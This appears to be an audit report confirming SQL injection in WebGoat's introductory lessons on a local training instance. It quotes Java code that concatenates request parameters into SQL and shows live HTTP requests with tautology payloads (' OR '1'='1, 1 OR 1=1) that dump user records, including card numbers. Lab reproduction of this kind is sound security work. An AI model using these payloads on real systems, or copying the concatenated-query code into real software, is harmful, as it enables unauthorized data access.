# H1 Audit — Independent Reproduction

**Hypothesis**: SQL Injection introduction lessons concatenate unsanitized request parameters into SQL (e.g. last_name into SELECT against user_data via Statement.executeQuery), allowing query logic to be altered.

**Class**: sqli  
**Location**: lessons/sqlinjection/introduction  
**Auditor method**: independent source review + live HTTP (no verifier evidence consulted)  
**Verdict**: **audited-confirmed**

---

## 1. Source review (independent)

Primary sink in `SqlInjectionLesson5a.java`:

```java
@PostMapping("/SqlInjection/assignment5a")
public AttackResult completed(
    @RequestParam String account, @RequestParam String operator, @RequestParam String injection) {
  return injectableQuery(account + " " + operator + " " + injection);
}

// ...
query = "SELECT * FROM user_data WHERE first_name = 'John' and last_name = '" + accountName + "'";
ResultSet results = statement.executeQuery(query);
```

`account` / `operator` / `injection` are concatenated into a SQL string and executed via `Statement.executeQuery` with no parameterization or escaping. Same pattern appears in sibling intro lessons (`SqlInjectionLesson5b` concatenates `userid`; `SqlInjectionLesson8`/`9` concatenate `last_name` into employees queries).

---

## 2. Live reproduction

**Target**: `http://localhost:8280/WebGoat`  
**Auth**: registered ephemeral user `audith1b07956` via `/registration` → `/register.mvc`, then used session cookie.

### Baseline (benign)

```http
POST /WebGoat/SqlInjection/assignment5a
Content-Type: application/x-www-form-urlencoded

account=Smith&operator=&injection=
```

**Observed**:
- `lessonCompleted`: false
- Output showed only John Smith rows from `user_data`
- Echoed query:  
  `SELECT * FROM user_data WHERE first_name = 'John' and last_name = 'Smith  '`

### Exploit (own payload)

Success criterion set before the request: response must (a) alter WHERE logic beyond a single last_name match and (b) return many `user_data` rows (including other users' CC numbers) that the benign request does not.

```http
POST /WebGoat/SqlInjection/assignment5a
Content-Type: application/x-www-form-urlencoded

account=' OR '1'='1&operator=&injection=
```

**Observed**:
- `lessonCompleted`: true
- `assignment`: SqlInjectionLesson5a
- Echoed query:  
  `SELECT * FROM user_data WHERE first_name = 'John' and last_name = '' OR '1'='1  '`
- Result set included many users (Joe Snow, John Smith, Jane Plane, Jolly Hershey, Grumpy, Peter Sand, Chaos Monkey, Mr Goat, etc.) with credit-card numbers — data not returned by the baseline request.

This demonstrates classic string-break + tautology injection against the `last_name` filter, altering query logic exactly as hypothesized.

### Secondary corroboration (same lesson package)

| Endpoint | Payload | Result |
|----------|---------|--------|
| `POST /SqlInjection/assignment5b` | `login_count=1&userid=1 OR 1=1` | `lessonCompleted: true`; query `... userid= 1 OR 1=1`; full `user_data` dump |
| `POST /SqlInjection/attack2` | full query string accepted and executed | confirms intro package runs unsanitized SQL via `Statement` |

---

## 3. Conclusion

Independently confirmed: request parameters in SQL Injection introduction lessons are concatenated into SQL and executed. Live payload `' OR '1'='1` on `last_name` (via `account`) changed query logic and returned unauthorized multi-row `user_data` results vs. baseline.

**audit_status**: audited-confirmed
